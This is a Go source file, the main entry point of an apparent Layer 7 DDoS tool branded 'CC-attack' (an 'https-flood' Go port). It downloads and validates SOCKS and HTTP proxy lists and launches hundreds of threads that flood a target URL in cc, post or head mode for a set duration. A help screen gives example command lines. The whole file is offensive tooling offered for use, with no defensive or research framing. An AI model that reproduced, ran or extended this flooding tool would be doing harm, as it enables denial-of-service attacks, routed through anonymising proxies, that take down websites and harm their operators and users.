package main

import (
	"fmt"
	"os"
	"os/signal"
	"path/filepath"
	"strconv"
	"strings"
	"syscall"
	"time"

	"github.com/abubakar508/https-flood/internal/attack"
	"github.com/abubakar508/https-flood/internal/proxy"
	"github.com/abubakar508/https-flood/internal/utils"
)

const (
	defaultMode       = "cc"
	defaultThreads    = 800
	defaultAttackTime = 60
	defaultOutFile    = "proxy.txt"
)

var (
	targetURL  string
	mode       string
	proxyVer   string
	proxyType  int
	threadNum  int
	attackTime int
	outFile    string
	cookies    string
	postData   string
	brute      bool
	doDownload bool
	doCheck    bool
	showHelp   bool
)

func main() {
	parseArgs()
	printBanner()
	if showHelp {
		printHelp()
		return
	}

	if doDownload {
		proxyType = resolveProxyType(proxyVer)
		fmt.Printf("> Downloading %s proxies...\n", proxy.TypeNames[proxyType])
		if err := proxy.Download(proxyType, outFile); err != nil {
			fmt.Fprintf(os.Stderr, "> Error downloading proxies: %v\n", err)
			return
		}
		fmt.Printf("> Downloaded proxy list as %s\n", outFile)
	}

	if _, err := os.Stat(outFile); os.IsNotExist(err) {
		fmt.Println("> Proxies file not found")
		return
	}

	proxies, err := proxy.NewListFromFile(outFile)
	if err != nil {
		fmt.Fprintf(os.Stderr, "> Error loading proxies: %v\n", err)
		return
	}
	fmt.Printf("> Number Of Proxies: %d\n", proxies.Len())

	if doCheck {
		proxyType = resolveProxyType(proxyVer)
		fmt.Println("> Checking proxies...")
		proxies.Check(proxyType, 100)
		proxies.Save(outFile)
	}

	if targetURL == "" {
		fmt.Println("> There is no target. End of process.")
		return
	}

	parsed, err := utils.ParseURL(targetURL)
	if err != nil {
		fmt.Fprintf(os.Stderr, "> %v\n", err)
		return
	}

	fmt.Printf("> Target: %s (port %d, %s)\n", parsed.Target, parsed.Port, parsed.Protocol)
	fmt.Printf("> Mode: %s\n", mode)
	fmt.Printf("> Threads: %d\n", threadNum)
	fmt.Printf("> Attack time: %d s\n", attackTime)
	fmt.Printf("> Proxy type: %s\n", proxyVer)
	fmt.Printf("> Brute (TCP_NODELAY): %v\n", brute)

	cfg := attack.Config{
		Target:   parsed.Target,
		Path:     parsed.Path,
		Port:     parsed.Port,
		Protocol: parsed.Protocol,
		Cookies:  cookies,
		PostData: postData,
		ProxyTyp: resolveProxyType(proxyVer),
		Brute:    brute,
		Mode:     mode,
	}

	stop := make(chan struct{})
	sigCh := make(chan os.Signal, 1)
	signal.Notify(sigCh, syscall.SIGINT, syscall.SIGTERM)

	fmt.Println("> Building threads...")
	go attack.Start(cfg, proxies, threadNum, stop)
	fmt.Println("> Flooding...")

	select {
	case <-time.After(time.Duration(attackTime) * time.Second):
		fmt.Print("\n> Attack finished.\n")
	case <-sigCh:
		fmt.Print("\n> Interrupted. Stopping...\n")
	}
	close(stop)
	time.Sleep(500 * time.Millisecond)
	fmt.Println("> Done.")
}

// ---------------------------------------------------------------------------
// Argument parsing
// ---------------------------------------------------------------------------

func parseArgs() {
	mode = defaultMode
	threadNum = defaultThreads
	attackTime = defaultAttackTime
	outFile = defaultOutFile
	proxyVer = "5"
	proxyType = proxy.TypeSOCKS5
	brute = false
	doDownload = false
	doCheck = false
	showHelp = false

	args := os.Args[1:]
	for i := 0; i < len(args); i++ {
		switch args[i] {
		case "-help", "-h", "--help":
			showHelp = true
		case "-url":
			if i+1 < len(args) {
				targetURL = args[i+1]
				i++
			}
		case "-m", "-mode":
			if i+1 < len(args) {
				v := strings.ToLower(args[i+1])
				if v == "cc" || v == "post" || v == "head" {
					mode = v
				} else {
					fmt.Println("> -m/-mode argument error (cc/post/head)")
					os.Exit(1)
				}
				i++
			}
		case "-v":
			if i+1 < len(args) {
				proxyVer = strings.ToLower(args[i+1])
				if proxyVer != "4" && proxyVer != "5" && proxyVer != "http" {
					fmt.Println("> -v argument error (only 4/5/http)")
					os.Exit(1)
				}
				i++
			}
		case "-t":
			if i+1 < len(args) {
				n, err := strconv.Atoi(args[i+1])
				if err != nil || n <= 0 {
					fmt.Println("> -t must be a positive integer")
					os.Exit(1)
				}
				threadNum = n
				i++
			}
		case "-b":
			if i+1 < len(args) {
				brute = args[i+1] == "1"
				i++
			}
		case "-cookies":
			if i+1 < len(args) {
				cookies = args[i+1]
				i++
			}
		case "-data":
			if i+1 < len(args) {
				dataBytes, err := os.ReadFile(args[i+1])
				if err != nil {
					fmt.Fprintf(os.Stderr, "> Error reading data file: %v\n", err)
					os.Exit(1)
				}
				postData = strings.TrimSpace(string(dataBytes))
				i++
			}
		case "-f":
			if i+1 < len(args) {
				outFile = args[i+1]
				i++
			}
		case "-s":
			if i+1 < len(args) {
				n, err := strconv.Atoi(args[i+1])
				if err != nil || n <= 0 {
					fmt.Println("> -s must be a positive integer")
					os.Exit(1)
				}
				attackTime = n
				i++
			}
		case "-down":
			doDownload = true
		case "-check":
			doCheck = true
		}
	}
}

func resolveProxyType(ver string) int {
	switch ver {
	case "4":
		return proxy.TypeSOCKS4
	case "5":
		return proxy.TypeSOCKS5
	case "http":
		return proxy.TypeHTTP
	default:
		return proxy.TypeSOCKS5
	}
}

// ---------------------------------------------------------------------------
// Banner
// ---------------------------------------------------------------------------

func printBanner() {
	fmt.Print(`
       /////    /////    /////////////
      CCCCC/   CCCCC/   | CC-attack |/
     CC/      CC/       |-----------|/
     CC/      CC/       |  Layer 7  |/
     CC/////  CC/////   | ddos tool |/
      CCCCC/   CCCCC/   |___________|/
 >--------------------------------------------->
                          Go port by L330n123 / abubakar508
                          Version 1.0.0
`)
}

// ---------------------------------------------------------------------------
// Help
// ---------------------------------------------------------------------------

func printHelp() {
	prog := filepath.Base(os.Args[0])
	fmt.Printf(`
===============  CC-attack help list (Go Port)  ===============
  -h / -help   | Show this message
  -url         | Set target URL
  -m / -mode   | Program mode (cc / post / head)  default: cc
  -data        | Post data file path (only for post mode)
               | Example: -data data.json
  -cookies     | Set cookies (e.g. 'id:xxx;ua:xxx')
  -v           | Proxy type: 4 / 5 / http          default: 5
  -t           | Number of threads                  default: 800
  -f           | Proxy file path                    default: proxy.txt
  -b           | Brute mode: 1=enable 0=disable     default: 0
  -s           | Attack duration in seconds          default: 60
  -down        | Download proxy list
  -check       | Check (validate) proxies
===============================================================

Examples:
  %s -url http://example.com -m cc -t 500 -s 30 -v 5
  %s -down -v 5 -f socks5.txt
  %s -url https://example.com -m post -data payload.txt -check
`, prog, prog, prog)
}
